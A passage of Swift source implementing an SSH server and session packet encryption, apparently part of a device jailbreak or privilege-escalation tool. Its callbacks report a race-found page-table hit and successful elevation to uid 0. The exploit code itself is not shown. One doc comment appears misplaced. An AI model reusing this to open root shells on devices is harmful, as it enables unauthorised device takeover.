                _ = try ChaChaPoly.Nonce(data: nonceBytes(seq: seqSend))
                // packet_length excludes the tag (RFC 4253 §6); the 4-byte
                // length field itself is encrypted with key2, counter 0.
                let lenPt = Data([(UInt32(packetLen) >> 24) & 0xFF, (UInt32(packetLen) >> 16) & 0xFF,
                                  (UInt32(packetLen) >> 8) & 0xFF, UInt32(packetLen) & 0xFF]
                    .map { UInt8($0) })
                let ks = chacha20Block(key: sendKey2, nonce: nonceBytes(seq: seqSend), counter: 0)
                var lenCt = Data()
                for i in 0..<4 {
                    lenCt.append(lenPt[i] ^ ks[ks.startIndex + i])
                }
                let ct = chachaXor(sendKey1, nonce: nonceBytes(seq: seqSend), counter: 1, data: plain)
                let polyKey = chacha20Block(key: sendKey1, nonce: nonceBytes(seq: seqSend), counter: 0).prefix(32)
                let tag = poly1305(lenCt + ct, key: polyKey)
                var out = lenCt
                out.append(ct)
                out.append(tag)
                conn.send(content: out, completion: .contentProcessed { _ in })
                seqSend += 1
            } catch {
                cleanup()
            }
        } else {
            var out = Data([(packetLen >> 24) & 0xFF, (packetLen >> 16) & 0xFF,
                            (packetLen >> 8) & 0xFF, packetLen & 0xFF]
                .map { UInt8($0) })
            out.append(plain)
            conn.send(content: out, completion: .contentProcessed { _ in })
            seqSend += 1
        }
    }

    /// connection. Not valid until read() delivers data.
    private func cleanup() {
        guard !closed else { return }
        log("session: closed")
        closed = true
        shell?.terminate()
        conn.cancel()
        onEnd?(id)
    }

    var machineID: String {
        var sys = utsname()
        uname(&sys)
        return withUnsafeBytes(of: &sys.machine) { raw in
            String(cString: raw.baseAddress!.assumingMemoryBound(to: CChar.self))
        }
    }
}

// MARK: - the listener the Agent talks to

public final class SSHServer: ObservableObject {

    @Published public private(set) var isRunning = false
    public let port: UInt16

    /// Verbose diagnostics (KEX guesses, auth, channel events).
    public var log: ((String) -> Void)?
    /// Called on main thread when a pte-structured hit is found via `race`.
    public var onHit: ((Int) -> Void)?
    /// Called on main thread when §4E elevation succeeds (uid=0).
    public var onRoot: (() -> Void)?

    private var listener: NWListener?
    private let queue = DispatchQueue(label: "spby.ssh")
    private var sessions: [UUID: SSHSession] = [:]

    public init(port: UInt16 = 2222) {
        self.port = port
    }

    public func start(completion: @escaping (Bool) -> Void = { _ in }) {
        queue.async { [weak self] in
            guard let self = self else { return }
            if self.listener != nil {
                DispatchQueue.main.async { completion(self.isRunning) }
                return
            }
            do {
                let listener = try NWListener(
                    using: .tcp, on: NWEndpoint.Port(rawValue: self.port)!)
                listener.newConnectionHandler = { [weak self] conn in
                    guard let self = self else { return }
                    self.log?("ssh: incoming connection")
                    let session = SSHSession(conn: conn,
                                              clientVersion: "",
                                              log: { self.log?($0) })
                    self.sessions[session.id] = session
                    session.onEnd  = { [weak self] id in
                        self?.sessions.removeValue(forKey: id)
                    }
                    session.onHit  = self.onHit
                    session.onRoot = self.onRoot
                    session.start()
                }
                listener.stateUpdateHandler = { [weak self] state in
                    guard let self = self else { return }
                    switch state {
                    case .ready:
                        DispatchQueue.main.async { self.isRunning = true }
                        self.log?("ssh: listening on port \(self.port)")
                    case .failed:
                        DispatchQueue.main.async { self.isRunning = false }
                        self.log?("ssh: listener failed")
                    default:
                        break
                    }
                }
                listener.start(queue: self.queue)
                self.listener = listener
            } catch {
                self.log?("ssh: could not open port \(self.port): \(error)")
                DispatchQueue.main.async {
                    completion(false)
                    self.isRunning = false
                }
                return
            }
        }
    }

    public func stop() {
        queue.async { [weak self] in
            guard let self = self else { return }
            for (_, session) in self.sessions { session.cancel() }
            self.sessions.removeAll()
            self.listener?.cancel()
            self.listener = nil
            DispatchQueue.main.async { self.isRunning = false }
        }
    }
}
